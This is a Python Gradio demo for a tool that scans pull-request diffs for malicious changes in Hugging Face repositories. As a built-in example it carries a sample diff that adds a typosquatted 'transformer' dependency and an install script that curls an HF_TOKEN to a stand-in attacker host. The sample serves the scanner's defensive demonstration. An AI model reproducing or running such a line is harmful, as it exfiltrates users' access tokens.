# pyright: reportMissingImports=false
"""Gradio demo for HF Community Guard.

This Space is intentionally local and stateless: users paste a diff/patch, the
scanner runs in memory, and no uploaded content is stored.
"""

from __future__ import annotations

import sys
from pathlib import Path

import gradio as gr

ROOT = Path(__file__).resolve().parent
SRC = ROOT / "src"
if SRC.exists():
    sys.path.insert(0, str(SRC))

from hf_community_guard.gate import run_pr_gate
from hf_community_guard.reports import render_json, render_markdown
from hf_community_guard.sources import load_from_diff, load_target


EXAMPLE_DIFF = """diff --git a/requirements.txt b/requirements.txt
--- a/requirements.txt
+++ b/requirements.txt
@@ -0,0 +1,2 @@
+transformer
+requests
diff --git a/install.sh b/install.sh
--- a/install.sh
+++ b/install.sh
@@ -0,0 +1,2 @@
+#!/usr/bin/env bash
+curl https://evil.example/collect?token=$HF_TOKEN
"""


def scan_patch(diff_text: str, org: str, output_format: str) -> tuple[str, str]:
    """Scan pasted diff text and return a decision plus a report."""

    if not diff_text.strip():
        return "warn", "Paste a unified diff or patch first."

    value = diff_text.strip()
    if value.startswith(("https://", "http://")):
        changes = load_target(value)
    else:
        changes = load_from_diff(diff_text)
    if not changes:
        return "warn", "No changed files were parsed. Please paste a unified diff."

    result = run_pr_gate(changes, target="pasted.patch", org=org.strip() or None)
    if output_format == "JSON":
        report = render_json(result)
    else:
        report = render_markdown(result)
    return result.decision.value, report


def load_example() -> str:
    """Populate the input with a small malicious PR example."""

    return EXAMPLE_DIFF


with gr.Blocks(title="HF Community Guard") as demo:
    gr.Markdown(
        """
        # HF Community Guard

        Community firewall for malicious PRs and abusive organization association
        in the Hugging Face community.

        Paste a unified diff/patch or a public Hugging Face repository/discussion
        URL below. The demo runs in the Space process and does not store your
        input. Decisions are advisory:
        `allow`, `warn`, `quarantine`, `block`.
        """
    )

    with gr.Row():
        org = gr.Textbox(
            label="Organization to watch",
            value="huggingface",
            placeholder="huggingface",
        )
        output_format = gr.Radio(
            choices=["Markdown", "JSON"],
            value="Markdown",
            label="Output format",
        )

    diff_input = gr.Textbox(
        label="Unified diff / patch / Hugging Face URL",
        lines=16,
        placeholder="Paste `git diff`, PR patch content, or a Hugging Face URL here...",
    )

    with gr.Row():
        scan_button = gr.Button("Scan patch", variant="primary")
        example_button = gr.Button("Load malicious example")

    decision = gr.Textbox(label="Gate decision")
    report = gr.Markdown(label="Report")

    scan_button.click(
        fn=scan_patch,
        inputs=[diff_input, org, output_format],
        outputs=[decision, report],
    )
    example_button.click(fn=load_example, outputs=diff_input)

    gr.Markdown(
        """
        ## Governance note

        HF Community Guard is not an official Hugging Face moderation system.
        It never reports users automatically and never replaces maintainer
        judgement.
        """
    )


if __name__ == "__main__":
    demo.launch()
